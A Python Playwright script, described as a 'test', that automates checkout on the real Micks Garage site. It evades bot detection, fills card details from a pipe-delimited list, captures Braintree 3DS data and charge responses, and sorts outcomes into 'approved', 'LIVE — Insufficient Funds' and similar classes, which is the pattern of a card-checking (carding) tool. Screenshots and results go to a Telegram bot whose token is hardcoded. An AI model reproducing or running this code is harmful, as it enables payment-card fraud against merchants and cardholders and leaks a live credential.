#!/usr/bin/env python3
# ============================================================
#  micks_test.py — Playwright test for Micks Garage Braintree
#  Flow: open → add to basket → checkout → tokenize → 3DS → charge
# ============================================================

import os
import re
import json
import time
import asyncio
import httpx
from datetime import datetime

from playwright.async_api import async_playwright

MICKS_URL = "https://www.micksgarage.com"
CHECKOUT_URL = "https://www.micksgarage.com/checkout"

SCREENSHOT_DIR = "screenshots"

TG_BOT_TOKEN = "7327856614:AAG9fY6rjp_wPKTLNnQCgoZdzagla3h9-80"
TG_CHAT_ID = "6843321125"

# Cards to test
TEST_CARDS = [
    "5332810000000022|06|2028|123",  # working 3DS frictionless
]

# Customer data
CUSTOMER = {
    "first_name": "Wafa",
    "last_name": "Bro",
    "email": "wafabro680@gmail.com",
    "phone": "+442013887682",
    "address1": "W46",
    "address2": "W49",
    "address3": "W36",
    "town": "Carifnia",
    "county": "Gdty",
    "postcode": "E46 F89",
    "country_code": "IM",  # Isle of Man
}

captured = {
    "payment_method_token": None,
    "nonce": None,
    "authorization_fingerprint": None,
    "df_reference_id": None,
    "lookup_response": None,
    "charge_response": None,
    "audit_response": None,
}

log_entries = []


def log(msg):
    line = f"[MICKS] {msg}"
    print(line, flush=True)
    log_entries.append(line)


async def tg_send_text(text):
    try:
        async with httpx.AsyncClient(timeout=30) as client:
            await client.post(
                f"https://api.telegram.org/bot{TG_BOT_TOKEN}/sendMessage",
                data={"chat_id": TG_CHAT_ID, "text": text[:4000]},
            )
    except Exception as e:
        print(f"[MICKS] tg_send_text err: {e}", flush=True)


async def tg_send_photo(path, caption=""):
    try:
        async with httpx.AsyncClient(timeout=60) as client:
            with open(path, "rb") as f:
                await client.post(
                    f"https://api.telegram.org/bot{TG_BOT_TOKEN}/sendPhoto",
                    files={"photo": f},
                    data={"chat_id": TG_CHAT_ID, "caption": caption[:1000]},
                )
    except Exception as e:
        print(f"[MICKS] tg_send_photo err: {e}", flush=True)


async def shot(page, name, caption=""):
    try:
        os.makedirs(SCREENSHOT_DIR, exist_ok=True)
        path = os.path.join(SCREENSHOT_DIR, f"{name}_{int(time.time())}.png")
        await page.screenshot(path=path, full_page=True)
        log(f"shot → {name}")
        await tg_send_photo(path, caption or name)
        return path
    except Exception as e:
        log(f"shot err: {e}")


async def main():
    await tg_send_text("🚀 Micks Garage test starting")
    log("start")

    async with async_playwright() as pw:
        browser = await pw.chromium.launch(
            headless=False,  # headless=False عشان تشوف browser
            args=[
                "--no-sandbox", "--disable-setuid-sandbox",
                "--disable-dev-shm-usage", "--disable-gpu",
                "--disable-blink-features=AutomationControlled",
                "--window-size=1280,900",
            ],
        )
        try:
            ctx = await browser.new_context(
                user_agent=(
                    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                    "AppleWebKit/537.36 (KHTML, like Gecko) "
                    "Chrome/139.0.0.0 Safari/537.36"
                ),
                viewport={"width": 1280, "height": 900},
                locale="en-GB",
                timezone_id="Europe/London",
            )
            await ctx.add_init_script("""
                Object.defineProperty(navigator, 'webdriver', {get: () => undefined});
                Object.defineProperty(navigator, 'plugins', {get: () => [1,2,3,4,5]});
                Object.defineProperty(navigator, 'languages', {get: () => ['en-GB','en']});
                Object.defineProperty(navigator, 'hardwareConcurrency', {get: () => 8});
            """)
            page = await ctx.new_page()

            # ═══════════════════ NETWORK HOOKS ═══════════════════
            async def on_request(req):
                url = req.url
                method = req.method
                try:
                    # Braintree payment method tokenize — raw token
                    if "api.braintreegateway.com" in url and "/payment_methods" in url and "/three_d_secure" not in url:
                        if method == "POST":
                            log(f"→ POST Braintree payment_methods: {url[:120]}")

                    # 3DS lookup
                    if "api.braintreegateway.com" in url and "/three_d_secure/lookup" in url:
                        log(f"→ POST 3DS lookup: {url[:120]}")
                        if req.post_data:
                            try:
                                j = json.loads(req.post_data)
                                captured["authorization_fingerprint"] = j.get("authorizationFingerprint")
                                captured["df_reference_id"] = j.get("dfReferenceId")
                                log(f"  dfReferenceId: {captured['df_reference_id']}")
                                log(f"  authorizationFingerprint: {str(captured['authorization_fingerprint'])[:80]}...")
                            except Exception:
                                pass

                    # Micks Garage charge
                    if "guestbraintreepostpayment" in url and method == "POST":
                        log(f"→ POST guestbraintreepostpayment")
                        if req.post_data:
                            try:
                                j = json.loads(req.post_data)
                                captured["payment_method_token"] = j.get("PaymentMethodToken")
                                log(f"  PaymentMethodToken: {captured['payment_method_token']}")
                            except Exception:
                                pass

                except Exception as e:
                    log(f"on_request err: {e}")

            async def on_response(resp):
                url = resp.url
                try:
                    # 3DS lookup response
                    if "api.braintreegateway.com" in url and "/three_d_secure/lookup" in url:
                        txt = await resp.text()
                        log(f"← 3DS lookup response: {resp.status}")
                        try:
                            j = json.loads(txt)
                            captured["lookup_response"] = j
                            pm = j.get("paymentMethod", {})
                            nonce = pm.get("nonce")
                            captured["nonce"] = nonce
                            tds = pm.get("threeDSecureInfo", {})
                            log(f"  nonce: {nonce}")
                            log(f"  3DS status: {tds.get('status')}")
                            log(f"  enrolled: {tds.get('enrolled')}")
                            log(f"  liabilityShifted: {tds.get('liabilityShifted')}")
                            log(f"  transStatus: {tds.get('authentication', {}).get('transStatus')}")
                            log(f"  paresStatus: {tds.get('paresStatus')}")
                            log(f"  eciFlag: {tds.get('eciFlag')}")
                            await tg_send_text(
                                f"← 3DS lookup response ({resp.status})\n"
                                f"nonce: {nonce}\n"
                                f"3DS status: {tds.get('status')}\n"
                                f"enrolled: {tds.get('enrolled')}\n"
                                f"liabilityShifted: {tds.get('liabilityShifted')}\n"
                                f"transStatus: {tds.get('authentication', {}).get('transStatus')}\n"
                                f"paresStatus: {tds.get('paresStatus')}\n"
                                f"eciFlag: {tds.get('eciFlag')}"
                            )
                        except Exception as e:
                            log(f"lookup parse err: {e}")

                    # Micks charge response
                    if "guestbraintreepostpayment" in url:
                        txt = await resp.text()
                        log(f"← charge response: {resp.status}")
                        try:
                            j = json.loads(txt)
                            captured["charge_response"] = j
                            status = j.get("Status")
                            err = j.get("ErrorDetails", {})
                            ec = err.get("ErrorCode")
                            emsg = err.get("ErrorMessage")
                            tid = j.get("TransactionID")
                            oid = j.get("OrderID")
                            log(f"  Status: {status}")
                            log(f"  ErrorCode: {ec}")
                            log(f"  ErrorMessage: {emsg}")
                            log(f"  TransactionID: {tid}")
                            log(f"  OrderID: {oid}")
                            # classify
                            classified = classify_micks(status, ec, emsg)
                            log(f"  → CLASSIFIED: {classified}")
                            await tg_send_text(
                                f"← charge response ({resp.status})\n"
                                f"Status: {status}\n"
                                f"ErrorCode: {ec}\n"
                                f"ErrorMessage: {emsg}\n"
                                f"TransactionID: {tid}\n"
                                f"OrderID: {oid}\n"
                                f"→ {classified}"
                            )
                        except Exception as e:
                            log(f"charge parse err: {e}")

                    # audit
                    if "/audit" in url and "micksgarage" in url:
                        txt = await resp.text()
                        log(f"← audit response: {resp.status}")
                        captured["audit_response"] = txt[:500]
                        await tg_send_text(f"← audit ({resp.status}): {txt[:500]}")

                except Exception as e:
                    log(f"on_response err: {e}")

            page.on("request", on_request)
            page.on("response", on_response)

            # ═══════════════════ STEP 1: OPEN + ADD TO BASKET ═══════════════════
            log("opening micksgarage.com")
            await page.goto(MICKS_URL, wait_until="domcontentloaded", timeout=60000)
            await page.wait_for_timeout(4000)
            await shot(page, "01_home", "01 — Home")

            # search product
            log("searching for Gripster Gloves")
            try:
                search = page.locator('input[type="search"], input[name="search"], input[placeholder*="search" i]').first
                if await search.count() > 0:
                    await search.click()
                    await search.fill("Gripster Skins Thick Orange Nitrile Gloves")
                    await search.press("Enter")
                    await page.wait_for_timeout(4000)
            except Exception as e:
                log(f"search err: {e}")

            await shot(page, "02_search", "02 — Search results")

            # click first product
            try:
                product = page.locator('a[href*="gripster"], [data-product], .product-item a').first
                if await product.count() > 0:
                    await product.click()
                    await page.wait_for_timeout(4000)
            except Exception as e:
                log(f"product click err: {e}")

            await shot(page, "03_product", "03 — Product page")

            # add to basket
            try:
                add_btn = page.locator('button:has-text("Add to Basket"), button:has-text("Add to Cart"), button:has-text("Add")').first
                if await add_btn.count() > 0:
                    await add_btn.click()
                    await page.wait_for_timeout(4000)
                    log("✓ added to basket")
            except Exception as e:
                log(f"add to basket err: {e}")

            await shot(page, "04_basket", "04 — After add to basket")

            # ═══════════════════ STEP 2: GO TO CHECKOUT ═══════════════════
            log("going to checkout")
            try:
                await page.goto("https://www.micksgarage.com/basket", wait_until="domcontentloaded", timeout=30000)
                await page.wait_for_timeout(3000)
                checkout_btn = page.locator('a:has-text("Checkout"), button:has-text("Checkout"), button:has-text("Proceed")').first
                if await checkout_btn.count() > 0:
                    await checkout_btn.click()
                    await page.wait_for_timeout(5000)
            except Exception as e:
                log(f"checkout err: {e}")

            await shot(page, "05_checkout", "05 — Checkout page")

            # ═══════════════════ STEP 3: FILL CUSTOMER DATA ═══════════════════
            log("filling customer data")

            async def fill_field(selectors, value):
                for sel in selectors:
                    try:
                        loc = page.locator(sel).first
                        if await loc.count() > 0:
                            await loc.click()
                            await page.wait_for_timeout(100)
                            await loc.fill(value)
                            await page.wait_for_timeout(100)
                            return True
                    except Exception:
                        continue
                return False

            await fill_field(['input[name="FirstName"]', 'input[placeholder*="First" i]', 'input[id*="first" i]'], CUSTOMER["first_name"])
            await fill_field(['input[name="LastName"]', 'input[placeholder*="Last" i]', 'input[id*="last" i]'], CUSTOMER["last_name"])
            await fill_field(['input[name="Email"]', 'input[type="email"]'], CUSTOMER["email"])
            await fill_field(['input[name="ConfirmEmail"]', 'input[placeholder*="Confirm" i]'], CUSTOMER["email"])
            await fill_field(['input[name="Phone"]', 'input[type="tel"]'], CUSTOMER["phone"])
            await fill_field(['input[name="Address1"]', 'input[placeholder*="Address" i]'], CUSTOMER["address1"])
            await fill_field(['input[name="Address2"]'], CUSTOMER["address2"])
            await fill_field(['input[name="Town"]', 'input[placeholder*="Town" i]', 'input[placeholder*="City" i]'], CUSTOMER["town"])
            await fill_field(['input[name="County"]', 'input[placeholder*="County" i]'], CUSTOMER["county"])
            await fill_field(['input[name="PostCode"]', 'input[placeholder*="Post" i]'], CUSTOMER["postcode"])
            await page.wait_for_timeout(1500)

            await shot(page, "06_filled", "06 — Form filled")

            # ═══════════════════ STEP 4: WAIT FOR BRAINTREE DROP-IN ═══════════════════
            log("waiting for Braintree Drop-in UI")
            await page.wait_for_timeout(5000)

            # find stripe / braintree iframe
            bt_frame = None
            for _ in range(30):
                for f in page.frames:
                    fu = f.url or ""
                    if "braintree" in fu or "payments.braintree-api.com" in fu:
                        bt_frame = f
                        log(f"✓ Braintree frame: {fu[:120]}")
                        break
                if bt_frame:
                    break
                await page.wait_for_timeout(500)

            # if no braintree frame — try to look for card input
            if not bt_frame:
                log("no braintree iframe — looking for card input directly")
                for sel in ['input[name*="card" i]', 'input[placeholder*="Card" i]', 'input[autocomplete="cc-number"]']:
                    try:
                        loc = page.locator(sel).first
                        if await loc.count() > 0:
                            bt_frame = page
                            log(f"✓ card input found: {sel}")
                            break
                    except Exception:
                        continue

            await shot(page, "07_braintree", "07 — Braintree Drop-in")

            # ═══════════════════ STEP 5: FILL CARD ═══════════════════
            if bt_frame:
                card_full = TEST_CARDS[0]
                parts = card_full.split("|")
                cc, mm, yy, cvv = parts[0], parts[1], parts[2][-2:], parts[3]
                log(f"filling card: {cc[:6]}****{cc[-4:]}")

                async def fill_card_input(selectors, value):
                    for sel in selectors:
                        try:
                            loc = bt_frame.locator(sel).first
                            if await loc.count() > 0:
                                await loc.click()
                                await page.wait_for_timeout(200)
                                await page.keyboard.press("Control+A")
                                await page.keyboard.press("Delete")
                                await page.keyboard.type(value, delay=80)
                                await page.keyboard.press("Tab")
                                await page.wait_for_timeout(300)
                                return True
                        except Exception:
                            continue
                    return False

                await fill_card_input(
                    ['input[name="credit-card-number"]', 'input[autocomplete="cc-number"]',
                     'input[name*="card" i]', '#credit-card-number'],
                    cc
                )
                await fill_card_input(
                    ['input[name="expiration"]', 'input[name="expiration-date"]',
                     'input[autocomplete="cc-exp"]', '#expiration'],
                    f"{mm}/{yy}"
                )
                await fill_card_input(
                    ['input[name="cvv"]', 'input[name="cvc"]',
                     'input[autocomplete="cc-csc"]', '#cvv'],
                    cvv
                )
                await page.wait_for_timeout(1000)
                await shot(page, "08_card_filled", "08 — Card filled")

            # ═══════════════════ STEP 6: PAY ═══════════════════
            log("clicking pay button")
            try:
                pay_btn = page.locator('button:has-text("Pay"), button:has-text("Place Order"), button:has-text("Complete")').first
                if await pay_btn.count() > 0:
                    await pay_btn.click()
                    log("✓ clicked pay")
            except Exception as e:
                log(f"pay click err: {e}")

            # ═══════════════════ STEP 7: WAIT FOR 3DS + CHARGE ═══════════════════
            log("waiting for 3DS + charge (up to 120s)...")
            await tg_send_text("⏳ waiting for 3DS + charge...")
            await page.wait_for_timeout(30000)
            await shot(page, "09_after_pay", "09 — After pay")
            await page.wait_for_timeout(30000)

            # ═══════════════════ FINAL ═══════════════════
            summary = {
                "payment_method_token": captured["payment_method_token"],
                "nonce": captured["nonce"],
                "authorization_fingerprint": str(captured["authorization_fingerprint"])[:50] + "..." if captured["authorization_fingerprint"] else None,
                "df_reference_id": captured["df_reference_id"],
                "charge_status": captured["charge_response"].get("Status") if captured["charge_response"] else None,
                "charge_error_code": captured["charge_response"].get("ErrorDetails", {}).get("ErrorCode") if captured["charge_response"] else None,
                "charge_error_message": captured["charge_response"].get("ErrorDetails", {}).get("ErrorMessage") if captured["charge_response"] else None,
            }
            log(f"FINAL: {json.dumps(summary, indent=2)}")
            await tg_send_text(f"=== FINAL ===\n{json.dumps(summary, indent=2)}")
            await tg_send_text("✅ Test complete")

        except Exception as e:
            log(f"❌ exception: {e}")
            await tg_send_text(f"❌ Exception: {e}")
        finally:
            await browser.close()


def classify_micks(status, error_code, error_msg):
    msg = (error_msg or "").lower()
    ec = error_code or 0

    if status == 1:
        return "CHARGE — approved"
    if ec == 0 and "three_d_secure" in msg:
        return "DECLINED — 3DS Failed"
    if ec == 1011 or "fraudulent" in msg:
        return "DECLINED — Fraud Rejected"
    if ec == 2044 or "call issuer" in msg:
        return "DECLINED — Call Issuer"
    if "insufficient" in msg:
        return "LIVE — Insufficient Funds"
    if status == 2:
        return f"DECLINED — {error_msg or 'Declined'}"
    return f"ERROR — {error_msg or f'Status {status}'}"


if __name__ == "__main__":
    asyncio.run(main())
